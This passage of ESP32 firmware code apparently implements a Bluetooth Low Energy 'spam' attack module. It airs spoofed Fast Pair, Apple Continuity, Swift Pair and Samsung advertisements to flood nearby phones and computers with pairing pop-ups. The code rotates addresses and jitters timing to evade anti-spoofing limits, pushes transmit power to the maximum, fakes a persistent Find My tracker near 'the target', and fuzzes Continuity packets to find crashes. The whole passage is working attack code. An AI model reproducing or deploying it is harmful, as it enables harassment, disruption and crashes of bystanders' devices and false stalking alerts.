            if (s_rollStage == 0) { vTaskDelay(pdMS_TO_TICKS(50)); continue; }
            if ((int32_t)(millis() - nextSwitch) >= 0) {       // dwell boundary → switch identity
                curIdx = (uint8_t)((curIdx + 1) % s_rollStage);
                RollSlot& ns = s_roll[curIdx];
                if (ns.showsLeft == 0) {                        // spent its budget → roll in a fresh face
                    s_rollLastSeen[ns.poolIdx] = millis();      // retiring model starts its cooldown
                    uint16_t nx = rollPickFresh();              // genuine model past the cooldown window
                    ns.poolIdx = nx;
                    s_rollLastSeen[nx] = millis();
                    for (int b = 0; b < 6; b++) ns.addr[b] = rnd8();
                    ns.addr[5] |= 0xC0;                         // brand-new fixed identity
                    ns.showsLeft = ROLL_SHOWS;
                } else {
                    ns.showsLeft--;
                }
                uint32_t base = s_dwellMs ? s_dwellMs : 4000;   // default 4 s — measured best dwell
                uint32_t jit  = base / 2 + (esp_random() % base);   // 0.5x..1.5x jittered dwell
                nextSwitch = millis() + jit;
            }
            RollSlot& d = s_roll[curIdx];
            int len = mkFastpairModel(buf, s_rollPool[d.poolIdx]);  // earbud (0x09) or watch (0x0A) pool
            ble_gap_adv_stop();
            ble_hs_id_set_rnd(d.addr);                          // SAME fixed address held all window
            if (ble_gap_adv_set_data(buf, len) == 0 &&
                ble_gap_adv_start(BLE_OWN_ADDR_RANDOM, NULL, BLE_HS_FOREVER, &pr, NULL, NULL) == 0) {
                s_packets++;
            }
            n++;
            uint8_t jiv = (uint8_t)(iv - iv / 4 + (esp_random() % (iv / 2 + 1)));  // ±25% cadence
            vTaskDelay(pdMS_TO_TICKS(jiv < 5 ? 5 : jiv));
            continue;
        }

        // KITCHEN STEALTH (0x0D): rolling Fast Pair cast = SUSTAINED Android backbone (same proven
        // 0x09 scheduler: one fixed-address genuine model on air per jittered dwell, retire+refresh
        // so it never trips the clamp or dead-ends on cooldown). On alternate ticks air ONE churned
        // Apple-action / Swift Pair / Samsung ad on a fresh NRPA — those have no anti-spoof clamp, so
        // churn is fine and iOS + Windows + Samsung get hit while Android keeps landing. This is the
        // fix for 0x06's decay (its Fast Pair component churned and self-blocked).
        if (s_attack == ATTACK_KITCHEN_STEALTH) {
            if (s_rollStage == 0) { vTaskDelay(pdMS_TO_TICKS(50)); continue; }
            if ((int32_t)(millis() - nextSwitch) >= 0) {       // dwell boundary → advance rolling cast
                curIdx = (uint8_t)((curIdx + 1) % s_rollStage);
                RollSlot& ns = s_roll[curIdx];
                if (ns.showsLeft == 0) {
                    s_rollLastSeen[ns.poolIdx] = millis();
                    uint16_t nx = rollPickFresh();
                    ns.poolIdx = nx; s_rollLastSeen[nx] = millis();
                    for (int b = 0; b < 6; b++) ns.addr[b] = rnd8();
                    ns.addr[5] |= 0xC0; ns.showsLeft = ROLL_SHOWS;
                } else {
                    ns.showsLeft--;
                }
                uint32_t base = s_dwellMs ? s_dwellMs : 4000;
                uint32_t jit  = base / 2 + (esp_random() % base);
                nextSwitch = millis() + jit;
            }
            static uint8_t ksx = 0;
            ksx++;
            ble_gap_adv_stop();
            int len;
            if (ksx & 1) {                                     // Android backbone: stealth FP identity
                RollSlot& d = s_roll[curIdx];
                len = mkFastpairModel(buf, s_rollPool[d.poolIdx]);
                ble_hs_id_set_rnd(d.addr);                     // FIXED address held across its dwell
            } else {                                           // interleave a no-clamp protocol on fresh NRPA
                rotateMac();
                switch ((ksx >> 1) % 3) {
                case 0:  len = mkAppleActionCode(buf, APPLE_ACTIONS[ksx % COUNTOF(APPLE_ACTIONS)]); break;
                case 1:  len = mkSwiftpair(buf); break;
                default: len = mkSamsung(buf); break;
                }
            }
            if (len > 0 && ble_gap_adv_set_data(buf, len) == 0 &&
                ble_gap_adv_start(BLE_OWN_ADDR_RANDOM, NULL, BLE_HS_FOREVER, &pr, NULL, NULL) == 0) {
                s_packets++;
            }
            n++;
            uint8_t jiv = (uint8_t)(iv - iv / 4 + (esp_random() % (iv / 2 + 1)));  // ±25% cadence
            vTaskDelay(pdMS_TO_TICKS(jiv < 5 ? 5 : jiv));
            continue;
        }

        // APPLE FIXED-CAST (0x0C): aired like the Fast Pair rolling path, but each slot airs an
        // Apple nearby-action with its OWN fixed address held across the dwell — a few persistent
        // "devices" instead of a new MAC every ad. On a dwell boundary we rotate slots; a spent
        // slot retires with a fresh address + the next action code. Tests whether iOS 17+ caps on
        // MAC churn (then this bypasses it) or a hard global limit (then it won't).
        if (s_attack == ATTACK_APPLE_FIXED) {
            if (s_appleCast == 0) { vTaskDelay(pdMS_TO_TICKS(50)); continue; }
            if ((int32_t)(millis() - nextSwitch) >= 0) {       // dwell boundary → switch identity
                curIdx = (uint8_t)((curIdx + 1) % s_appleCast);
                AppleSlot& ns = s_apple[curIdx];
                if (ns.showsLeft == 0) {                        // spent → fresh identity + next action
                    for (int b = 0; b < 6; b++) ns.addr[b] = rnd8();
                    ns.addr[5] |= 0xC0;
                    ns.actIdx    = s_appleActNext++ % COUNTOF(APPLE_ACTIONS);
                    ns.showsLeft = ROLL_SHOWS;
                } else {
                    ns.showsLeft--;
                }
                uint32_t base = s_dwellMs ? s_dwellMs : 4000;   // default 4 s dwell
                uint32_t jit  = base / 2 + (esp_random() % base);   // 0.5x..1.5x
                nextSwitch = millis() + jit;
            }
            AppleSlot& d = s_apple[curIdx];
            int len = mkAppleActionCode(buf, APPLE_ACTIONS[d.actIdx]);
            ble_gap_adv_stop();
            ble_hs_id_set_rnd(d.addr);                          // SAME fixed address all window
            if (ble_gap_adv_set_data(buf, len) == 0 &&
                ble_gap_adv_start(BLE_OWN_ADDR_RANDOM, NULL, BLE_HS_FOREVER, &pr, NULL, NULL) == 0) {
                s_packets++;
            }
            n++;
            uint8_t jiv = (uint8_t)(iv - iv / 4 + (esp_random() % (iv / 2 + 1)));  // ±25% cadence
            vTaskDelay(pdMS_TO_TICKS(jiv < 5 ? 5 : jiv));
            continue;
        }

        // UNKNOWN-TRACKER ALERT (0x0E): one stable Find My offline-finding identity, fixed key +
        // fixed derived MAC held for the whole session → a single separated tracker persistently
        // near the target. No churn (a churning tracker wouldn't read as "the same one following").
        if (s_attack == ATTACK_TRACKER) {
            int len = mkFindMy(buf);
            ble_gap_adv_stop();
            ble_hs_id_set_rnd(s_fmAddr);                        // key-derived fixed MAC
            if (ble_gap_adv_set_data(buf, len) == 0 &&
                ble_gap_adv_start(BLE_OWN_ADDR_RANDOM, NULL, BLE_HS_FOREVER, &pr, NULL, NULL) == 0) {
                s_packets++;
            }
            n++;
            uint16_t tiv = s_intervalMs < 5 ? 5 : s_intervalMs;  // ~AirTag cadence if left at default
            vTaskDelay(pdMS_TO_TICKS(tiv));
            continue;
        }

        // CRASH-HUNT: malformed Continuity, each packet echoed over serial for repro.
        if (s_attack == ATTACK_FUZZ) {
            int flen = mkFuzz(buf, s_appleVariant);
            ble_gap_adv_stop();
            rotateMac();
            bool aired = (ble_gap_adv_set_data(buf, flen) == 0 &&
                          ble_gap_adv_start(BLE_OWN_ADDR_RANDOM, NULL, BLE_HS_FOREVER, &pr, NULL, NULL) == 0);
            if (aired) s_packets++;
            Serial.printf("FZ %08lX %lu %d ", (unsigned long)s_fuzzSeed, (unsigned long)s_fuzzIdx, aired ? 1 : 0);
            for (int k = 0; k < flen; k++) Serial.printf("%02X", buf[k]);
            Serial.println();
            s_fuzzIdx++;
            vTaskDelay(pdMS_TO_TICKS(iv));
            continue;
        }

        int len = buildPacket(s_attack, buf);
        if (len <= 0) { vTaskDelay(pdMS_TO_TICKS(50)); continue; }
        ble_gap_adv_stop();
        uint8_t hold = s_macHold ? s_macHold : 1;
        if (n % hold == 0) rotateMac();   // fresh NRPA every `macHold` advertisements
        n++;
        if (ble_gap_adv_set_data(buf, len) == 0 &&
            ble_gap_adv_start(BLE_OWN_ADDR_RANDOM, NULL, BLE_HS_FOREVER, &pr, NULL, NULL) == 0) {
            s_packets++;
        }
        vTaskDelay(pdMS_TO_TICKS(iv));
    }
    s_task = nullptr;
    vTaskDelete(nullptr);
}

// ── lifecycle / getters ──────────────────────────────────────────────────────
bool BleSpamModule::start(uint8_t attack) {
    if (attack < ATTACK_APPLE || attack > ATTACK_TRACKER) return false;
    if (s_running) stop();
    if (SpamModule::isRunning()) SpamModule::stop();   // one BLE broadcaster on the shared radio
    if (attack == ATTACK_FASTPAIR_REAL)                                   // earbud fixed cast
        buildVirtualDevices(s_macHold, FASTPAIR_REAL, (uint16_t)COUNTOF(FASTPAIR_REAL));
    if (attack == ATTACK_FASTPAIR_WATCH_FIXED)                            // universal watch fixed cast
        buildVirtualDevices(s_macHold, FASTPAIR_WATCH, (uint16_t)COUNTOF(FASTPAIR_WATCH));
    if (attack == ATTACK_FASTPAIR_ROLL) {                                // earbud rolling pool
        s_rollPool = ROLL_POOL; s_rollPoolN = (uint16_t)COUNTOF(ROLL_POOL);
        rollInit(s_macHold);                                             // macHold = cast size (<=4)
    }
    if (attack == ATTACK_FASTPAIR_WATCH) {                               // universal watch rolling pool
        s_rollPool = FASTPAIR_WATCH; s_rollPoolN = (uint16_t)COUNTOF(FASTPAIR_WATCH);
        rollInit(s_macHold);
    }
    if (attack == ATTACK_APPLE_FIXED)                                    // Apple stable-MAC fixed cast
        appleFixedInit(s_macHold);                                       // macHold = cast size (<=8)
    if (attack == ATTACK_KITCHEN_STEALTH) {                              // great kitchen sink: FP roll backbone
        s_rollPool = ROLL_POOL; s_rollPoolN = (uint16_t)COUNTOF(ROLL_POOL);
        rollInit(s_macHold ? s_macHold : 3);                            // <=4 cast stays clamp-safe
    }
    if (attack == ATTACK_TRACKER)                                        // one stable Find My tracker identity
        trackerInit();
    if (attack == ATTACK_FUZZ) {
        s_fuzzSeed = esp_random(); if (s_fuzzSeed == 0) s_fuzzSeed = 1;  // new coverage each run
        s_fuzzState = s_fuzzSeed; s_fuzzIdx = 0;                         // seed echoed per packet for replay
    }
    // Crank advertising TX power to the ESP32 max (+9 dBm) for maximum reach — the stock
    // ports leave this at the default. Only the ADV power type is touched, so the app's
    // connection link is unaffected.
    NimBLEDevice::setPower(ESP_PWR_LVL_P9, ESP_BLE_PWR_TYPE_ADV);
    s_attack  = attack;
    s_packets = 0;
    s_running = true;
    xTaskCreatePinnedToCore(task, "ble_spam", 4096, nullptr, 1, &s_task, 0);
    ESP_LOGI(TAG, "BLE pop-up spam START attack=0x%02X", attack);
    return true;
}

void BleSpamModule::stop() {
    if (!s_running) return;
    s_running = false;
    for (int i = 0; i < 30 && s_task; i++) vTaskDelay(pdMS_TO_TICKS(20));
    NimBLEDevice::setPower(ESP_PWR_LVL_P3, ESP_BLE_PWR_TYPE_ADV);   // restore default ADV power
    // Restore the app's normal advertising so it stays discoverable / can reconnect.
    ble_gap_adv_stop();
    NimBLEAdvertising* adv = NimBLEDevice::getAdvertising();
    if (adv) {
        // CRITICAL reconnect + pairing-popup fix: the spoof advertised via the RAW NimHS API
        // (ble_gap_adv_set_data), which changes the controller payload but leaves NimBLE's
        // m_advDataSet=true — so a plain adv->start() SKIPS rebuilding and never re-emits our
        // control advert (service 6e400001 + name). Worse, the leftover Fast Pair payload keeps
        // airing on our real address, triggering pairing popups until a reboot. Force
        // m_advDataSet=false (setScanResponse) ALWAYS — even while the app is still connected —
        // so that whenever advertising next starts (here, or in onDisconnect) it rebuilds the
        // real fields instead of re-airing the stale spoof payload.
        adv->setScanResponse(true);
        NimBLEServer* srv = NimBLEDevice::getServer();
        if (srv == nullptr || srv->getConnectedCount() == 0) adv->start();  // not connected: re-air now
    }
    s_attack = 0;
}

void BleSpamModule::setTuning(uint8_t intervalMs, uint8_t macHold, uint8_t appleVariant) {
    if (intervalMs != 0) s_intervalMs = intervalMs < 5 ? 5 : intervalMs;
    if (macHold != 0)    s_macHold = macHold;
    if (appleVariant <= 3) s_appleVariant = appleVariant;
    ESP_LOGI(TAG, "tuning: interval=%ums macHold=%u appleVariant=%u",
             s_intervalMs, s_macHold, s_appleVariant);
}

void BleSpamModule::setActionCode(uint8_t c) {
    s_actionCode = c;   // 0 restores round-robin; nonzero pins one Continuity action (banner/card research)
    ESP_LOGI(TAG, "actionCode=0x%02X", c);
}

void BleSpamModule::setDwellSec(uint8_t s) {
    if (s == 0) return;
    if (s > 60) s = 60;
    s_dwellMs = (uint16_t)s * 1000;
    ESP_LOGI(TAG, "stealth dwell=%us", s);
}

void BleSpamModule::setCooldownSec(uint8_t s) {
    if (s == 0) return;
    if (s < 5)   s = 5;
    if (s > 120) s = 120;
    s_rollCooldownMs = (uint32_t)s * 1000;
    ESP_LOGI(TAG, "roll cooldown=%us", s);
}
uint8_t BleSpamModule::cooldownSec() { return (uint8_t)(s_rollCooldownMs / 1000); }

void BleSpamModule::setPacing(uint8_t burstSec, uint8_t quietSec) {
    if (burstSec > 120) burstSec = 120;
    if (quietSec > 120) quietSec = 120;
    s_burstSec = burstSec;      // 0 = continuous (pacing off)
    s_quietSec = quietSec;
    ESP_LOGI(TAG, "pacing burst=%us quiet=%us", burstSec, quietSec);
}
uint8_t BleSpamModule::burstSec() { return s_burstSec; }
uint8_t BleSpamModule::quietSec() { return s_quietSec; }

bool     BleSpamModule::isRunning()       { return s_running; }
uint8_t  BleSpamModule::attack()          { return s_attack; }
uint32_t BleSpamModule::packets()         { return s_packets; }
uint8_t  BleSpamModule::tuneIntervalMs()  { return s_intervalMs; }
uint8_t  BleSpamModule::tuneMacHold()     { return s_macHold; }
uint8_t  BleSpamModule::tuneAppleVariant(){ return s_appleVariant; }
uint8_t  BleSpamModule::dwellSec()        { return (uint8_t)(s_dwellMs / 1000); }
